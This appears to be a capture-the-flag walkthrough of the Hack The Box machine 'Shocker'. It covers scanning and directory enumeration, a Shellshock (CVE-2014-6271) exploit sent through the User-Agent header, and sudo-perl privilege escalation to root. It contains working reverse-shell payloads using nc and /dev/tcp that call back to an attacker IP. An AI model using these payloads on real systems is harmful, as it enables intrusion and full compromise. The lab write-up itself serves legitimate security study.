## Nmap scan 

```
PORT     STATE SERVICE VERSION                      
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))                                                 
| http-methods:           
|_  Supported Methods: GET HEAD POST OPTIONS                                                          
|_http-server-header: Apache/2.4.18 (Ubuntu)                                                          
|_http-title: Site doesn't have a title (text/html).                                                  
2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:            
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)                                        
|   256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:77:3a:48 (ECDSA)                                       
|_  256 e6:ac:27:a3:b5:a9:f1:12:3c:34:a5:5d:5b:eb:3d:e9 (ED25519)                                     
```

## Inspecting port 80

add x.x.x.x shocker.htb

Not found any subdomain 


enumerate directory 


```
└─# dirsearch -u http://shocker.htb                                                                 
d as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html                            
  from pkg_resources import DistributionNotFound, VersionConflict                                   
                                                                                                    
  _|. _ _  _  _  _ _|_    v0.4.3                                                                    
 (_||| _) (/_(_|| (_| )                                                                             
                                                                                                    
Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460        
                                                                                                    
Output File: /home/flalisse/reports/http_shocker.htb/_25-09-14_19-41-58.txt                         
                                                                                                    
Target: http://shocker.htb/                                                                                                                                                                          
[19:41:58] Starting:                                                                                
[19:42:00] 403 -  300B  - /.htaccess_orig                                                           
[19:42:00] 403 -  302B  - /.htaccess.sample                                                         
[19:42:00] 403 -  300B  - /.htaccess.save                                                           
[19:42:00] 403 -  300B  - /.htaccess.bak1                                                           
[19:42:00] 403 -  300B  - /.htaccess.orig                                                           
[19:42:00] 403 -  298B  - /.htaccess_sc                                                             
[19:42:00] 403 -  297B  - /.ht_wsr.txt                                                              
[19:42:00] 403 -  301B  - /.htaccess_extra                                                          
[19:42:00] 403 -  298B  - /.htaccessBAK                                                             
[19:42:00] 403 -  298B  - /.htaccessOLD                                                             
[19:42:00] 403 -  290B  - /.htm                                                                     
[19:42:00] 403 -  299B  - /.htaccessOLD2                                                            
[19:42:00] 403 -  291B  - /.html                                                                    
[19:42:00] 403 -  300B  - /.htpasswd_test                                                           
[19:42:00] 403 -  297B  - /.httr-oauth                                                              
[19:42:00] 403 -  296B  - /.htpasswds
[19:42:13] 403 -  294B  - /cgi-bin/                  
[19:42:34] 403 -  299B  - /server-status             
[19:42:34] 403 -  300B  - /server-status/
                                                     
Task Completed

```




## CGI BIN folder discovery 

Enumeration -> found user.sh script with 200 http response


## Inspect 

uptime of the script in /cgi-bin


## Exploit CVE-2014-6271 


```
echo -e "HEAD /cgi-bin/status HTTP/1.1\r\nUser-Agent: () { :;}; /usr/bin/nc 10.10.14.4 443 -e /bin/sh\r\nHost: vulnerable\r\nConnection: close\r\n\r\n" | nc vulnerable 80


payload for the box : 

curl -H "user-agent: () { :; }; echo; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.4/4444 0
>&1'" http://shocker.htb/cgi-bin/user.sh

```

## Priv escalation 


```
shelly@Shocker:/home/shelly$ sudo -l
sudo -l
Matching Defaults entries for shelly on Shocker:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bi

User shelly may run the following commands on Shocker:
    (root) NOPASSWD: /usr/bin/perl
```

Get documentation on GTFO BINS 

https://gtfobins.github.io/gtfobins/perl/


Payload 
```
sudo perl -e 'exec "/bin/sh";'
```


## Get root flag 
```
cd /root/
cat root.txt
```


